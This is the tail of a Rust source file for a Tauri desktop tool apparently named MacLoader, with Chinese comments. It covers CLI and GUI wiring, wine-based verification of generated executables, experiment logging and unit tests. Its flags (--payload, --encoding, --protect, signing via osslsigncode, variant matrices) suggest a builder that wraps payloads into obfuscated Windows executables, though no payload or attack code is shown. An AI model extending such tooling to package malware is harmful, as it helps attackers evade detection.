        let ok = rows.iter().filter(|r| r.ok).count();
        println!();
        println!("[matrix] 完成: {} 个成功, {} 个失败", ok, rows.len() - ok);

        if argv.iter().any(|a| a == "--matrix-verify") {
            let vb = get("--verify-backend").unwrap_or_else(|| "wine".into());
            let vc = get("--verify-cmd").unwrap_or_default();
            let vt = get("--verify-timeout")
                .and_then(|v| v.parse().ok())
                .unwrap_or(30_000);
            for row in rows.iter().filter(|r| r.ok) {
                let vr = builder::verify::verify(
                    &row.output,
                    &builder::verify::VerifyOpts {
                        backend: vb.clone(),
                        timeout_ms: vt,
                        command: vc.clone(),
                    },
                );
                let (good, note) = match &vr {
                    Ok(v) => (v.ok, format!("{} ms {}", v.elapsed_ms, v.error)),
                    Err(e) => (false, e.clone()),
                };
                println!("  [verify] {:<14} {}", row.suffix, if good { "通过" } else { "未通过" });
                if let Ok(bytes) = std::fs::read(&row.output) {
                    let _ = builder::experiments::append(&builder::experiments::Record {
                        ts: std::time::SystemTime::now()
                            .duration_since(std::time::UNIX_EPOCH)
                            .map(|d| d.as_secs() as i64)
                            .unwrap_or(0),
                        kind: "verify".into(),
                        label: row.suffix.clone(),
                        sha256: builder::hash::sha256_hex(&bytes),
                        size: bytes.len() as u64,
                        score: None,
                        verify_ok: Some(good),
                        verify_backend: vb.clone(),
                        seed: builder::rng::configured_seed(),
                        opts: serde_json::Value::Null,
                        note,
                    });
                }
            }
        }

        builder::variants::print_table(&rows);
        return if ok == 0 { 1 } else { 0 };
    }

    let r = builder::generate::generate(&opts);
    println!("{}", r.log);
    if r.ok {
        let _ = builder::profile::save_last(&opts);
    }
    if r.ok {
        0
    } else {
        1
    }
}

/* ============================ main ============================ */

fn main() {
    // 桌面环境启动的 GUI 进程 PATH 可能很贫瘠（macOS 从 Finder 启动不含
    // /opt/homebrew/bin），会导致 brew / osslsigncode 等外部工具
    // 「明明装了却找不到」。这里补齐，之后所有 Command 与 which() 都能命中。
    // Windows 不需要（注册表 PATH 已完整，见 platform::bootstrap_path）。
    let std_path = builder::platform::bootstrap_path();
    if !std_path.is_empty() {
        let cur_path = std::env::var("PATH").unwrap_or_default();
        let sep = builder::platform::path_sep();
        if !cur_path
            .split(sep)
            .any(|d| d == "/opt/homebrew/bin")
        {
            std::env::set_var("PATH", format!("{std_path}{sep}{cur_path}"));
        }
    }

    let argv: Vec<String> = std::env::args().collect();
    if argv
        .iter()
        .any(|a| matches!(a.as_str(), "--cli" | "--help" | "--version"))
    {
        std::process::exit(run_cli(&argv));
    }

    tauri::Builder::default()
        .plugin(tauri_plugin_dialog::init())
        .invoke_handler(tauri::generate_handler![
            app_version,
            check_env,
            has_brew,
            host_info,
            install_deps,
            list_icons,
            pick_file,
            generate,
            inspect_exe,
            verify_exe,
            experiments_list,
            experiments_stats,
            experiments_clear,
            run_matrix,
            ws_generate,
            ws_matrix,
            ws_wrap,
            profile_save,
            profile_list,
            profile_load,
            profile_delete,
            last_opts,
            option_values,
            list_dir,
            reveal
        ])
        .run(tauri::generate_context!())
        .expect("MacLoader 启动失败");
}

/* ============================ 集成测试辅助 ============================ */

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn known_flags_cover_all_documented_options() {
        // 防止 cli_usage 写了新的参数却忘了加进 KNOWN_FLAGS，
        // 否则用户按文档敲的参数会被当成未知参数报错。
        for f in [
            "--payload",
            "--out-dir",
            "--name",
            "--arch",
            "--encoding",
            "--mode",
            "--protect",
            "--matrix",
            "--inspect",
            "--ws",
        ] {
            assert!(KNOWN_FLAGS.contains(&f), "{f} 未在 KNOWN_FLAGS 里");
        }
    }

    #[test]
    fn dependency_install_allowlist_rejects_unknown_packages() {
        validate_brew_packages(&["mingw-w64".into(), "osslsigncode".into()])
            .expect("已知依赖应通过");
        assert!(validate_brew_packages(&["curl".into()]).is_err());
    }

    #[test]
    fn cli_rejects_unknown_flag() {
        // run_cli 会 process::exit，所以这里只验证解析逻辑本身
        let argv = vec![
            "--cli".to_string(),
            "--payload".to_string(),
            "x".to_string(),
            "--bogus".to_string(),
        ];
        let unknown: Vec<&str> = argv
            .iter()
            .skip(1)
            .filter(|a| {
                a.starts_with("--") && a.as_str() != "--cli" && !KNOWN_FLAGS.contains(&a.as_str())
            })
            .map(|a| a.as_str())
            .collect();
        assert_eq!(unknown, vec!["--bogus"]);
    }

    #[test]
    fn usage_lists_every_encoding() {
        let u = cli_usage();
        for e in ENC_VALUES {
            assert!(u.contains(e), "用法里缺少 {e}");
        }
    }

    #[test]
    fn option_values_match_constants() {
        let e = option_values();
        assert_eq!(e.encoding.len(), ENC_VALUES.len());
        assert_eq!(e.mode.len(), MODE_VALUES.len());
        assert!(e.encoding.contains(&"chunk".to_string()));
    }

    #[test]
    fn inspect_rejects_missing_file() {
        assert!(builder::inspect::inspect("/no/such/file.exe").is_err());
    }
}
